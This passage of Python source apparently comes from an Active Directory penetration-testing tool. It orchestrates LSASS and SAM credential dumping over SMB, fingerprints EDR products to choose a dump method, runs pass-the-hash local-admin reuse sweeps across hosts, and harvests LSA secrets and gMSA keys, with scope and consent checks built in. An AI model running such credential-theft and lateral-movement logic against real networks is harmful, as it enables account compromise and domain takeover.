        tier_label = f"{len(hosts)} hosts"
    if not dc_hosts:
        print_warning("No LSASS campaign target is inside the engagement scope.")
        return

    # Sample fingerprint on the first DC to drive method selection
    fp_sample: HostFingerprint | None = None
    try:
        config_sample = _build_smb_config_from_shell(shell, dc_hosts[0], domain)
        with Progress(
            SpinnerColumn(style=_ICE),
            TextColumn(f"[{_MUTED}]Fingerprinting {dc_hosts[0]}...[/{_MUTED}]"),
            transient=True,
            console=_CONSOLE,
        ) as prog:
            prog.add_task("")
            fp_sample = _run_native_async(
                probe_endpoint_posture(
                    config_sample,
                    dump_label="LSASS",
                    host=dc_hosts[0],
                    shell=shell,
                    announce=False,
                )
            )
        if fp_sample and fp_sample.detected_products:
            intel.record_host_products(
                config_sample.target_ip,
                [(p.name, p.category) for p in fp_sample.detected_products],
            )
        if fp_sample:
            ranked = LsassMethodSelector.rank(fp_sample, intel)
            _render_fingerprint_panel(fp_sample, ranked)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        fp_sample = None

    ranked = LsassMethodSelector.rank(
        fp_sample or HostFingerprint(target_ip="sample"), intel
    )
    best_method = ranked[0]

    # Confirmation panel: offer to expand from DCs to all hosts
    proceed, selected_hosts = _lsass_campaign_confirmation(
        dc_hosts, tier_label, hosts, best_method
    )
    if not proceed:
        return

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  LSASS Campaign[/bold {_ICE}]"
        f"  [{_MUTED}]{tier_label}  ·  {len(selected_hosts)} hosts  ·  {best_method.name}[/{_MUTED}]\n"
    )

    coverage = SweepCoverage()
    with sweep_step("lsass_bulk_dump", label="LSASS bulk dump") as step:
        results = _run_native_async(
            _run_lsass_campaign_async(
                shell,
                selected_hosts,
                domain,
                workspace_dir,
                best_method.name,
                intel,
                should_stop=step.should_stop,
                coverage=coverage,
            )
        )

        _CONSOLE.print()
        _render_lsass_campaign_summary(results)
        finish_sweep_step(step, coverage)
        announce_not_checked(label="LSASS bulk dump", coverage=coverage)


# ---------------------------------------------------------------------------
# SAM local-admin detection + reuse helpers
# ---------------------------------------------------------------------------

# Credential row for the stream: extra field signals admin status
_SAM_ADM_BADGE = f"[bold {_LAVA}][ADM][/bold {_LAVA}]"
_SAM_USR_BADGE = f"[{_MUTED}][usr][/{_MUTED}]"


def _sam_admin_extras(cred: Any) -> str:
    """Return the extras string for DumpDisplay.stream_credential."""
    badge = _SAM_ADM_BADGE if getattr(cred, "is_local_admin", False) else _SAM_USR_BADGE
    parts = [f"RID:{cred.rid}", badge]
    is_enabled = getattr(cred, "is_enabled", True)
    nt_hash = str(getattr(cred, "nt_hash", "") or "").lower()
    if not is_enabled:
        parts.append(f"[{_MUTED}]DISABLED[/{_MUTED}]")
    elif nt_hash == _EMPTY_NTLM_HASH:
        parts.append(f"[{_AMBER}]BLANK PWD[/{_AMBER}]")
    return "  ".join(parts)


def _build_local_admin_reuse_matrix(
    results: list[tuple[str, Any]],
) -> dict[tuple[str, str], list[str]]:
    """Pure data: map (username, nt_hash) → [hosts where cred is local admin].

    Only includes credentials where ``is_local_admin=True`` on at least one host.
    The same (username, hash) pair seen on multiple hosts means password reuse.
    """
    matrix: dict[tuple[str, str], list[str]] = {}
    for host, result in results:
        if not getattr(result, "success", False):
            continue
        for cred in getattr(result, "credentials", ()):
            if not getattr(cred, "is_local_admin", False):
                continue
            key = (cred.username, cred.nt_hash)
            matrix.setdefault(key, []).append(host)
    return matrix


def _render_sam_reuse_matrix(
    matrix: dict[tuple[str, str], list[str]],
    attack_steps_generated: int = 0,
) -> None:
    """Premium Rich panel: local admin reuse matrix sorted by impact.

    High-reuse credentials (≥3 hosts) get a lava highlight.
    Single-host admin creds get a quieter acid color.
    """
    if not matrix:
        _CONSOLE.print(
            Panel(
                f"[{_MUTED}]No local admin credentials found for reuse analysis.[/{_MUTED}]",
                title=f"[{_MUTED}]Local Admin Reuse[/{_MUTED}]",
                border_style=_MUTED,
                padding=(0, 1),
            )
        )
        return

    table = Table(
        box=rbox.SIMPLE,
        show_header=True,
        header_style=f"bold {_ICE}",
        pad_edge=False,
        show_edge=False,
    )
    table.add_column("", width=3, no_wrap=True)
    table.add_column("User", style=f"bold {_ACID}", min_width=18, no_wrap=True)
    table.add_column("Hash", style=_MUTED, width=10, no_wrap=True)
    table.add_column("Admin on", justify="right", width=8)
    table.add_column("Status", no_wrap=True)

    sorted_creds = sorted(matrix.items(), key=lambda x: len(x[1]), reverse=True)
    for (username, nt_hash), admin_hosts in sorted_creds:
        n = len(admin_hosts)
        if n >= 3:
            icon = f"[bold {_LAVA}]⚡[/bold {_LAVA}]"
            count_cell = f"[bold {_LAVA}]{n}[/bold {_LAVA}]"
            status_cell = f"[bold {_LAVA}]Pwn3d × {n}[/bold {_LAVA}]"
        elif n >= 2:
            icon = f"[{_AMBER}]⚡[/{_AMBER}]"
            count_cell = f"[{_AMBER}]{n}[/{_AMBER}]"
            status_cell = f"[{_AMBER}]Pwn3d × {n}[/{_AMBER}]"
        else:
            icon = f"[{_ACID}]·[/{_ACID}]"
            count_cell = f"[{_ACID}]{n}[/{_ACID}]"
            status_cell = f"[{_ACID}]admin (1 host)[/{_ACID}]"
        table.add_row(icon, username, nt_hash[:8] + "…", count_cell, status_cell)

    total_pwned = sum(len(h) for h in matrix.values())
    high_reuse = sum(1 for h in matrix.values() if len(h) >= 3)

    lines: list[str] = []
    if high_reuse:
        lines.append(
            f"[bold {_LAVA}]  ⚡  {high_reuse} credential{'s' if high_reuse != 1 else ''}"
            f" reused across 3+ hosts[/bold {_LAVA}]"
        )
    if attack_steps_generated:
        lines.append(
            f"[{_MUTED}]  →  {attack_steps_generated} localadminpassreuse"
            f" attack step{'s' if attack_steps_generated != 1 else ''} generated[/{_MUTED}]"
        )

    title_color = _LAVA if high_reuse else (_AMBER if total_pwned > 1 else _ACID)
    _CONSOLE.print(
        Panel(
            "\n".join(lines) if lines else "",
            title=f"[bold {title_color}]⚡  Local Admin Reuse Matrix[/bold {title_color}]",
            subtitle=f"[{_MUTED}]{total_pwned} Pwn3d combinations[/{_MUTED}]",
            border_style=title_color,
            padding=(0, 1),
        )
    )
    _CONSOLE.print(table)


async def _run_native_local_admin_reuse_check_async(
    shell: Any,
    domain: str,
    username: str,
    nt_hash: str,
    targets_file: str,
    should_stop: Any = None,
    coverage: SweepCoverage | None = None,
    hosts_in_scope: list[str] | None = None,
) -> None:
    """Native replacement for netexec --local-auth reuse check (single cred).

    ``hosts_in_scope`` is the member-host list a caller already partitioned by
    the engagement scope (one operator line for a whole multi-credential run);
    without it the targets are read from ``targets_file`` and partitioned here,
    before the 445 probe.

    Honours the scan control plane through ``check_smb_privilege_batch``: after
    a stop no new host is tried and ``coverage`` names the hosts left unchecked.

    Reads targets from ``targets_file``, runs local-account SMB checks in
    parallel, streams Pwn3d!/not-admin results live, and records attack steps.
    Domain controllers are never targeted (``local_reuse_targets``): a local
    sign-in there is a sign-in as the DOMAIN account of the same name. The
    caller (``_offer_native_local_admin_reuse``) tells the operator once.
    """
    from adscan_internal.services.local_reuse_targets import (
        domain_controller_matcher,
        split_out_domain_controllers,
    )

    is_dc = domain_controller_matcher(shell, domain)
    if hosts_in_scope is not None:
        hosts = list(hosts_in_scope)
    else:
        hosts, _skipped_dcs = split_out_domain_controllers(
            _load_native_bulk_hosts(targets_file), is_dc
        )
    # Engagement scope before the 445 probe: nothing is refused when the caller
    # already partitioned (``hosts_in_scope``), so the operator reads one line.
    scope = _dump_targets_in_scope(
        shell,
        hosts,
        domain=domain,
        what="Local admin reuse check",
        surface="local_admin_reuse_check",
    )
    note_outside_scope(coverage, scope.refused_items)
    hosts = scope.allowed
    if not hosts:
        print_warning("No member hosts found for the local admin reuse check.")
        return

    concurrency = _native_dump_concurrency("sam")  # 20 (auth-only, low overhead)

    _CONSOLE.print(
        f"\n[bold {_ICE}]◉  Local Admin Reuse[/bold {_ICE}]"
        f"  [{_MUTED}]{username}  ·  {len(hosts)} hosts[/{_MUTED}]\n"
    )

    # Pre-flight TCP probe: filter offline hosts before paying the auth cost.
    # Centralized via host_reachability_filter so every bulk-host caller (SAM
    # dumps, LSA dumps, RDP/WinRM sweeps) uses the same vocabulary and tuning.
    # The liveness gate is a fan-out of its own: it asks the engagement scope
    # about each host right before its probe. A host kept out since the
    # partition above is outside the scope, not offline.
    reach = await filter_reachable_hosts(hosts, port=445, scope_surface="local_admin_reuse_check")
    note_outside_scope(coverage, scope_excluded_hosts(reach))
    print_reachability_summary(reach, service_label="SMB", console=_CONSOLE)
    if not reach.reachable:
        render_no_reachable_panel(
            reach, operation_label="Local Admin Reuse", console=_CONSOLE
        )
        return
    reachable_hosts = list(reach.reachable)
    offline_hosts = list(reach.offline)

    # Local-auth through the one local-account config SSOT. This used to set
    # ``auth_domain`` to the AD domain, which put the AD domain in the NTLM
    # domain field: the target forwarded the logon to a domain controller, so
    # the attempt tested the DOMAIN account of that name (raising its failed
    # sign-in count on every host) instead of the local one.
    configs = [
        local_account_privilege_config(
            host=h,
            username=username,
            credential=nt_hash,
            is_hash=True,
            timeout=10,
            is_domain_controller=is_dc,
        )
        for h in reachable_hosts
    ]

    pwned_hosts: list[str] = []

    with Progress(
        SpinnerColumn(style=_ICE),
        BarColumn(bar_width=28, style=_MUTED, complete_style=_ICE),
        MofNCompleteColumn(),
        TextColumn("[{task.percentage:>3.0f}%]", style=_MUTED),
        TimeElapsedColumn(),
        console=_CONSOLE,
        transient=False,
    ) as prog:
        task_id = prog.add_task("", total=len(configs))
        results = await check_smb_privilege_batch(
            configs,
            max_concurrency=concurrency,
            should_stop=should_stop,
            coverage=coverage,
            shell=shell,
        )
        for r in results:
            prog.advance(task_id)
            if r.status == SMBPrivilegeStatus.ADMIN:
                pwned_hosts.append(r.target_ip)
                _CONSOLE.print(
                    f"  [{_LAVA}]⚡  Pwn3d![/{_LAVA}]"
                    f"  [{_ACID}]{r.display_host}[/{_ACID}]"
                    f"  [{_MUTED}]local admin confirmed[/{_MUTED}]"
                )
            elif r.status == SMBPrivilegeStatus.NOT_ADMIN:
                _CONSOLE.print(
                    f"  [{_MUTED}]·   {r.display_host}  not admin[/{_MUTED}]"
                )

    _CONSOLE.print()
    n_pwned = len(pwned_hosts)
    if n_pwned:
        _CONSOLE.print(
            Panel(
                f"[bold {_LAVA}]  ⚡  Pwn3d on {n_pwned} host{'s' if n_pwned != 1 else ''}[/bold {_LAVA}]\n"
                f"[{_MUTED}]  user: {username}  ·  local admin reuse confirmed[/{_MUTED}]",
                title=f"[bold {_LAVA}]⚡  Local Admin Reuse Found[/bold {_LAVA}]",
                border_style=_LAVA,
                padding=(0, 1),
            )
        )
        # Record attack steps for each Pwn3d host
        for h in pwned_hosts:
            try:
                shell.add_credential(
                    domain,
                    username,
                    nt_hash,
                    h,
                    "smb",
                    verify_local_credential=False,
                    prompt_local_reuse_after=False,
                    ui_silent=True,
                    credential_origin="credential_reuse",
                )
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
    else:
        summary_lines = [
            f"[{_MUTED}]  {username} is not local admin on any reachable host.[/{_MUTED}]",
            (
                f"[{_MUTED}]  {len(reachable_hosts)} reachable"
                f"  ·  {len(offline_hosts)} offline (skipped)"
                f"  ·  {len(hosts)} total[/{_MUTED}]"
            ),
        ]
        _CONSOLE.print(
            Panel(
                "\n".join(summary_lines),
                title=f"[{_MUTED}]Local Admin Reuse[/{_MUTED}]",
                border_style=_MUTED,
                padding=(0, 1),
            )
        )


def _offer_native_local_admin_reuse(
    shell: Any,
    domain: str,
    admin_creds: list[Any],
) -> None:
    """After single-host SAM dump: offer native reuse check for admin creds.

    Gated by the ``module:local_credential_reuse`` scan-policy check through the
    shared consent seam (``cli/smb.local_credential_reuse_consented``): off in
    the policy means nothing is sent, and an unattended run proceeds only when a
    policy in force enables it.
    """
    from adscan_internal.cli.smb import local_credential_reuse_consented
    from adscan_internal.services.scan_phases import LOCAL_CREDENTIAL_REUSE_CHECK_ID
    from adscan_internal.services.scan_policy_enforcement import gate_check_runner

    # Refuse before describing the offer; the consent seam below re-checks.
    if not gate_check_runner(shell, LOCAL_CREDENTIAL_REUSE_CHECK_ID):
        return

    workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
    targets_file, _ = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
    )
    if not targets_file:
        return

    from adscan_internal.services.local_reuse_targets import (
        announce_skipped_domain_controllers,
        domain_controller_matcher,
        split_out_domain_controllers,
    )

    member_hosts, skipped_dcs = split_out_domain_controllers(
        _load_native_bulk_hosts(targets_file), domain_controller_matcher(shell, domain)
    )
    announce_skipped_domain_controllers(skipped_dcs, domain=domain)
    # One engagement-scope partition for the whole run (every recovered
    # credential is tried against the same hosts), before the prompt counts them.
    member_hosts = _dump_targets_in_scope(
        shell,
        member_hosts,
        domain=domain,
        what="Local admin reuse check",
        surface="local_admin_reuse_check",
    ).allowed
    n_hosts = len(member_hosts)
    if not n_hosts:
        return

    concurrency = _native_dump_concurrency("sam")
    est_s = max(n_hosts // concurrency, 1) * 3
    est_label = f"~{est_s // 60}m {est_s % 60}s" if est_s >= 60 else f"~{est_s}s"

    _CONSOLE.print(
        Panel(
            f"[{_ACID}]  {len(admin_creds)} local admin credential{'s' if len(admin_creds) != 1 else ''} found.[/{_ACID}]\n"
            f"[{_MUTED}]  Run reuse check against {n_hosts} hosts? ({est_label}, concurrency {concurrency})[/{_MUTED}]",
            title=f"[bold {_ICE}]◈  Local Admin Reuse Check[/bold {_ICE}]",
            border_style=_ICE,
            padding=(0, 1),
        )
    )

    if not local_credential_reuse_consented(shell, prompt=f"  [{_ICE}]Proceed?[/{_ICE}]"):
        return

    coverage = SweepCoverage()
    with sweep_step(
        "local_admin_reuse_check", label="Local admin reuse check", unit="host checks"
    ) as step:
        for index, cred in enumerate(admin_creds):
            if step.should_stop():
                untried = len(admin_creds) - index
                print_warning(
                    f"Local admin reuse check stopped: {untried} recovered "
                    f"credential{'s were' if untried != 1 else ' was'} not tried."
                )
                break
            _run_native_async(
                _run_native_local_admin_reuse_check_async(
                    shell,
                    domain,
                    cred.username,
                    cred.nt_hash,
                    targets_file,
                    should_stop=step.should_stop,
                    coverage=coverage,
                    hosts_in_scope=member_hosts,
                )
            )
        finish_sweep_step(step, coverage)
        announce_not_checked(
            label="Local admin reuse check", coverage=coverage, unit="host checks"
        )


def _build_native_sam_reuse_candidates(
    *,
    credentials: list[Any],
    source_host: str,
) -> list[dict[str, Any]]:
    """Build SAM-derived reuse candidates for native single-host dumps."""
    candidates: list[dict[str, Any]] = []
    seen: set[tuple[str, str, str]] = set()
    for cred in credentials:
        username = str(getattr(cred, "username", "") or "").strip()
        nt_hash = str(getattr(cred, "nt_hash", "") or "").strip()
        if not username or not nt_hash:
            continue
        if nt_hash.lower() == _EMPTY_NTLM_HASH:
            # Blank-password account: the empty-string NTLM hash is not a
            # usable credential, so it must never be offered as a reuse/spray
            # candidate.
            continue
        rid = str(getattr(cred, "rid", "-") or "-").strip() or "-"
        key = (username.casefold(), rid, nt_hash.lower())
        if key in seen:
            continue
        seen.add(key)
        candidates.append(
            {
                "username": username,
                "rid": rid,
                "source_hosts": 1,
                "source_hostnames": [source_host] if source_host else [],
                "credential": nt_hash,
                "credential_was_cracked": False,
            }
        )
    return candidates


def _report_failed_dump_attempt(
    shell: Any,
    *,
    technique: str,
    dump_label: str,
    domain: str,
    host: str,
    fp: Any,
    exc: BaseException,
) -> None:
    """Report a dump that raised, to the operator and to the client record.

    The raising path used to return before both: the live interference panel is
    gated on the returned result, and the attempt record came after it. So the
    reads an endpoint product interrupted on every attempt, which are the whole
    point of this reporting, were the ones that produced nothing at all.

    An exception carrying a repeated pipe teardown is recorded as an
    interruption; anything else stays undetermined and is attributed to no
    product. Best-effort throughout: a failed dump must not also fail here.
    """
    try:
        from adscan_internal.services.exploitation.native_dump_service import (
            is_interrupted_read_failure,
        )

        interrupted = is_interrupted_read_failure(exc)
        if interrupted:
            render_edr_interference_hint(
                dump_label=dump_label, fp=fp, confirmed=fp is not None
            )
        record_attempt(
            shell,
            technique=technique,
            domain=domain,
            host=host,
            fp=fp,
            outcome=outcome_for(success=False, interrupted_every_retry=interrupted),
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as report_exc:  # noqa: BLE001 — never mask the real failure
        telemetry.capture_exception(report_exc)
        print_exception(exception=report_exc)


def _native_execute_dump_sam(
    shell: Any,
    *,
    domain: str,
    host: str,
    auth_username: str | None,
) -> None:
    """Native SAM dump: hive download + SAMR admin tag + inline admin badges.

    After the dump, if admin credentials are found, offers a native reuse
    check (replaces netexec --local-auth) against all SMB targets.
    """
    if not _dump_host_in_scope(shell, host, domain, "SAM"):
        return
    display = DumpDisplay()
    workspace_dir = _native_workspace_dir(shell, domain)
    config = _build_smb_config_from_shell(shell, host, domain)
    svc = NativeDumpService()

    # Probe the host's endpoint posture BEFORE the dump, so the operator sees
    # what they are walking into rather than only learning of it from a
    # PIPE_BROKEN afterwards. One probe feeds the pre-flight panel, the
    # client-report posture stamp below, and the post-failure hint.
    fp = _run_native_async(
        probe_endpoint_posture(config, dump_label="SAM", host=host, shell=shell)
    )

    display.operation_header("SAM Dump", host=host, phases=4)
    display.phase_start(1, 4, "Building SMB connection")
    display.phase_start(2, 4, "Saving SAM + SYSTEM hives via remote registry")
    display.phase_start(3, 4, "Downloading hive files over SMB")
    display.phase_start(4, 4, "Parsing credentials  ·  tagging Administrators")

    try:
        result = _run_native_async(svc.dump_sam(config, workspace_dir=workspace_dir))
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        # A dump that RAISED is the case this feature was built for, and it was
        # the one case that left no trace: the live hint is gated on the
        # returned result, the attempt record came after it, so a read the EDR
        # interrupted on every attempt produced neither. Observed live against
        # a CrowdStrike-protected host: the run ended on a bare SMB error with
        # no panel telling the operator it was very likely the product, which
        # is the exact confusion the panel exists to prevent.
        _report_failed_dump_attempt(
            shell,
            technique="DumpSAM",
            dump_label="SAM",
            domain=domain,
            host=host,
            fp=fp,
            exc=exc,
        )
        display.phase_error(f"SAM dump failed: {exc}")
        return

    # Stamp the defensive-posture context onto the DumpSAM attack-step edge,
    # mirroring the DumpLSASS pattern exactly (derive + stamp, best-effort).
    # ``_update_active_attack_graph_step_status`` merges the notes into the
    # step details ONLY when a DumpSAM attack-step is active — a no-op for
    # a run outside an attack path (the REPL `dump_*` commands, or `adscan execute dump_*`).
    try:
        posture_notes = derive_registry_posture_notes(
            success=result.success,
            source_method=result.source_method,
            inline_retry_exhausted=result.inline_retry_exhausted,
            fp=fp,
        )
        updater = getattr(shell, "_update_active_attack_graph_step_status", None)
        if callable(updater):
            updater(
                domain=domain,
                status="success" if result.success else "attempted",
                notes=posture_notes,
            )
    except Exception as exc:  # noqa: BLE001 — posture stamping must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[dump_sam] posture-context stamp skipped: {exc}")
    # Record this attempt for the client's endpoint-defense section. Separate
    # from the edge stamp above, which is a no-op outside an attack path: this
    # covers the workbench and `adscan execute` runs too, which are exactly
    # where an operator tests one host against one product.
    try:
        record_attempt(
            shell,
            technique="DumpSAM",
            domain=domain,
            host=host,
            fp=fp,
            outcome=outcome_for(
                success=result.success,
                interrupted_every_retry=result.inline_retry_exhausted,
            ),
            source_method=result.source_method,
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as exc:  # noqa: BLE001 — a record must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


    # Live operator heads-up: fires immediately at the moment of failure, so
    # the operator does not mistake endpoint interference for an ADscan bug.
    if result.inline_retry_exhausted:
        try:
            render_edr_interference_hint(dump_label="SAM", fp=fp, confirmed=True)
        except Exception as exc:  # noqa: BLE001 — a terminal hint must never break the dump
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    if not result.success:
        display.phase_error(result.error or "SAM dump failed")
        return

    if not result.credentials:
        display.no_credentials_found("SAM")
        return

    admin_creds: list[Any] = []
    counts: dict[CredentialType, int] = {CredentialType.SAM: 0}

    # Phase 1: display only (Live active, no console prints allowed).
    display.start_credential_stream("SAM Hashes  ·  [ADM] = local admin")
    try:
        for cred in result.credentials:
            account = f"{domain}\\{cred.username}" if domain else cred.username
            display.stream_credential(
                CredentialType.SAM,
                account,
                cred.nt_hash,
                extras=_sam_admin_extras(cred),
            )
            counts[CredentialType.SAM] += 1
            if (
                cred.is_local_admin
                and cred.nt_hash
                and cred.nt_hash.lower() != _EMPTY_NTLM_HASH
            ):
                admin_creds.append(cred)
    finally:
        display.stop_credential_stream()

    # Phase 2: persist (Live stopped, console is clean).
    source_steps = _build_dump_source_steps(
        domain=domain, dump_kind="SAM", host=host, auth_username=auth_username
    )
    add_kwargs: dict[str, Any] = {"source_steps": source_steps} if source_steps else {}
    # Tag every SAM-extracted local account so the Compromised Credentials views
    # attribute it to the SAM dump rather than rendering an empty method.
    add_kwargs["credential_origin"] = "sam_dump"
    for cred in result.credentials:
        nt_hash_clean = str(getattr(cred, "nt_hash", "") or "").strip().lower()
        if nt_hash_clean == _EMPTY_NTLM_HASH:
            # Blank-password accounts (Guest/DefaultAccount/WDAGUtilityAccount,
            # etc.) hash to the well-known empty-string NTLM value. It is not a
            # usable credential, so never store it. The display table still
            # shows it tagged as blank for situational awareness.
            print_info_debug(
                "[sam_dump] Skipping blank-password account "
                f"{mark_sensitive(cred.username, 'user')} on "
                f"{mark_sensitive(host, 'hostname')}: empty NTLM hash is "
                "not a usable credential."
            )
            continue
        try:
            _persist_dumped_credential(
                shell,
                domain,
                cred.username,
                cred.nt_hash,
                host,
                "smb",
                verify_local_credential=False,
                prompt_local_reuse_after=False,
                ui_silent=True,
                **add_kwargs,
            )
        except Exception as add_exc:
            telemetry.capture_exception(add_exc)
            print_exception(exception=add_exc)
            print_warning(
                f"Could not persist credential for {cred.username}: {add_exc}"
            )

    display.summary(counts, sum(counts.values()), host, elapsed=0)

    # The reuse checks (local admin reuse across hosts, domain-account reuse,
    # and the cracking that feeds them) follow from the dump's result; they are
    # not the dump. Inside an attack-path step they run once the step has
    # reported; outside one they run here, as before.
    _sam_credentials = list(result.credentials)

    def _validate_sam_reuse() -> None:
        # Offer native local admin reuse check for single-host dumps
        if admin_creds:
            _offer_native_local_admin_reuse(shell, domain, admin_creds)

        _run_optional_domain_account_reuse_validation(
            shell=shell,
            domain=domain,
            candidates=_resolve_reuse_candidate_credentials(
                shell=shell,
                candidates=_build_native_sam_reuse_candidates(
                    credentials=_sam_credentials,
                    source_host=host,
                ),
            ),
            source_scope="SAM dump (single host)",
            local_validation_results=[],
        )

    run_after_step_settles(shell, FOLLOWUP_CREDENTIAL_REUSE_VALIDATION, _validate_sam_reuse)


# ---------------------------------------------------------------------------
# LSA secret attribution — a ``_SC_*`` key is a service, never an account
# ---------------------------------------------------------------------------

def _harvest_hint(count: int, singular: str, plural: str) -> str:
    """Return ``"<n> <noun>"`` with the noun agreeing with the number."""
    return f"{count} {singular if count == 1 else plural}"


def _hostname_candidates_for_target(
    shell: Any,
    *,
    domain: str,
    host: str,
) -> list[str]:
    """Return the hostnames the workspace has already resolved for an address.

    Best-effort: an empty list simply means the caller has no name for this
    target and must say so rather than substitute one.
    """
    try:
        from adscan_internal.services.kerberos_hostname_inventory import (
            load_workspace_ip_hostname_inventory,
        )

        workspace_dir = str(getattr(shell, "current_workspace_dir", "") or "")
        domains_dir = str(getattr(shell, "domains_dir", "domains") or "domains")
        if not workspace_dir or not domain:
            return []
        inventory = load_workspace_ip_hostname_inventory(
            workspace_dir=workspace_dir, domains_dir=domains_dir, domain=domain
        )
        return list(inventory.get(str(host or "").strip(), []) or [])
    except Exception as exc:  # noqa: BLE001 - a missing name is not a failure
        print_info_debug(f"[lsa] hostname inventory lookup failed: {exc}")
        return []


def _resolve_dumped_machine_account(
    shell: Any,
    *,
    domain: str,
    host: str,
    computer_name: str | None,
) -> "tuple[str | None, str]":
    """Name the machine account of the host a dump was taken from.

    Returns ``(machine_account, reason)``; ``reason`` is filled only when the
    host could not be named, and the caller then records the recovered material
    as unattributed rather than filing it under another machine.
    """
    from adscan_internal.services.lsa_secret_attribution import (
        resolve_machine_account_principal,
    )

    candidates: list[str] = []
    if not str(computer_name or "").strip():
        candidates = _hostname_candidates_for_target(shell, domain=domain, host=host)
    return resolve_machine_account_principal(
        computer_name=computer_name,
        host=host,
        hostname_candidates=candidates,
    )


def _attribute_lsa_secrets_for_host(
    shell: Any,
    secrets: "tuple[Any, ...] | list[Any]",
    *,
    domain: str,
    host: str,
    machine_account: str,
) -> "dict[str, Any]":
    """Resolve each recovered ``_SC_*`` secret to the account it belongs to.

    The gMSA candidates come from the attack graph's ``ReadGMSAPassword`` edges
    for this host's machine account: a member server only caches a managed
    password it is authorised to read, so the edge the collector already
    recorded identifies the owning account without touching the domain again.
    """
    from adscan_internal.services.lsa_secret_attribution import (
        attribute_lsa_secret,
        classify_lsa_secret_key,
        INTERNAL_LSA_SECRET_NAMES,
        LsaSecretKind,
    )

    gmsa_candidates: list[str] = []
    try:
        from adscan_internal.services.attack_graph_service import load_attack_graph
        from adscan_internal.services.lsa_secret_attribution import (
            gmsa_candidates_for_host,
        )

        gmsa_candidates = gmsa_candidates_for_host(
            load_attack_graph(shell, domain), machine_account
        )
    except Exception as exc:  # noqa: BLE001 - attribution degrades to evidence
        print_exception(exception=exc)
        print_info_debug(f"[lsa] gMSA candidate lookup failed: {exc}")

    attributions: dict[str, Any] = {}
    for secret in secrets:
        name = str(getattr(secret, "name", "") or "")
        if not name or name in INTERNAL_LSA_SECRET_NAMES:
            continue
        kind, _service = classify_lsa_secret_key(name)
        if kind is LsaSecretKind.OTHER and not getattr(secret, "plaintext", None):
            continue
        try:
            attributions[name] = attribute_lsa_secret(
                name,
                plaintext=getattr(secret, "plaintext", None),
                raw=getattr(secret, "raw", None),
                host=host,
                domain=domain,
                service_logon_accounts=(
                    {_service: secret.service_account}
                    if _service and getattr(secret, "service_account", None)
                    else {}
                ),
                gmsa_candidates=gmsa_candidates,
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(f"[lsa] attribution failed for a secret: {exc}")
    return attributions


def _persist_attributed_lsa_secrets(
    shell: Any,
    attributions: "dict[str, Any]",
    *,
    domain: str,
    host: str,
    auth_username: str | None,
) -> None:
    """Store each attributed LSA secret in the credential store it belongs to.

    A domain service account goes to the domain store under its own
    sAMAccountName; an account local to the dumped host goes to that host's
    local store; a gMSA is a domain principal, so its derived NT hash and
    Kerberos keys are stored under the gMSA's own name. Nothing is ever stored
    under the ``_SC_*`` registry key, and an unattributable secret is not stored
    as a credential at all — it would only produce an account that cannot
    authenticate.
    """
    from adscan_internal.cli.creds import store_kerberos_principal_material
    from adscan_internal.services.lsa_secret_attribution import (
        LsaSecretKind,
        LsaSecretScope,
    )

    for attributed in attributions.values():
        if not attributed.is_credential:
            if attributed.evidence_reason:
                print_info_debug(
                    f"[lsa] {attributed.key_name}: recorded as evidence — "
                    f"{attributed.evidence_reason}"
                )
            continue

        try:
            if attributed.kind is LsaSecretKind.GMSA_MANAGED_PASSWORD:
                # Store the Kerberos key material first: in an AES-only domain a
                # verification bind with the NT hash alone would fail before the
                # AES keys are available to fall back on.
                store_kerberos_principal_material(
                    shell=shell,
                    domain=domain,
                    username=attributed.principal,
                    nt_hash=attributed.secret,
                    aes256=attributed.aes256,
                    aes128=attributed.aes128,
                    source="lsa_secrets",
                    target_host=host,
                )
                shell.add_credential(
                    domain,
                    attributed.principal,
                    attributed.secret,
                    source_steps=_build_dump_source_steps(
                        domain=domain,
                        dump_kind="LSA",
                        host=host,
                        auth_username=auth_username,
                        credential_username=attributed.principal,
                        secret=attributed.secret,
                    ),
                    skip_hash_cracking=True,
                    prompt_for_user_privs_after=False,
                    credential_origin="gmsa",
                )
                continue

            if attributed.scope is LsaSecretScope.LOCAL:
                _persist_dumped_credential(
                    shell,
                    domain,
                    attributed.principal,
                    attributed.secret,
                    host,
                    "smb",
                    verify_local_credential=False,
                    prompt_local_reuse_after=False,
                    ui_silent=True,
                    credential_origin="lsa_secrets",
                )
                continue

            _persist_dumped_credential(
                shell,
                domain,
                attributed.principal,
                attributed.secret,
                source_steps=_build_dump_source_steps(
                    domain=domain,
                    dump_kind="LSA",
                    host=host,
                    auth_username=auth_username,
                    credential_username=attributed.principal,
                    secret=attributed.secret,
                ),
                prompt_for_user_privs_after=True,
                credential_origin="lsa_secrets",
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)


def _write_lsa_evidence_file(
    shell: Any,
    result: Any,
    attributions: "dict[str, Any]",
    *,
    domain: str,
    host: str,
    machine_account: str | None,
    machine_account_reason: str = "",
) -> None:
    """Write every recovered LSA secret to the workspace, attributed or not.

    Material that cannot be tied to an account is still worth keeping — it is
    evidence of what the host caches, and a later finding may attribute it. It
    belongs in the workspace record, not in the credential store.
    """
    from adscan_internal.services.lsa_secret_attribution import (
        INTERNAL_LSA_SECRET_NAMES,
        MACHINE_ACCOUNT_SECRET_NAME,
    )

    domains_dir = getattr(shell, "domains_dir", "") or ""
    if not domains_dir:
        return

    output_path = _dump_output_path(
        domains_dir=domains_dir,
        domain=domain,
        dump_kind="lsa",
        requested_host=host,
    )
    try:
        lines = [f"# LSA secrets  ·  {host}  ·  {domain}", ""]
        if result.machine_account_nt_hash:
            if machine_account:
                lines.append(
                    f"[machine account] {machine_account} -> "
                    f"{result.machine_account_nt_hash}"
                )
            else:
                # Recoverable, but naming it after another host would be a
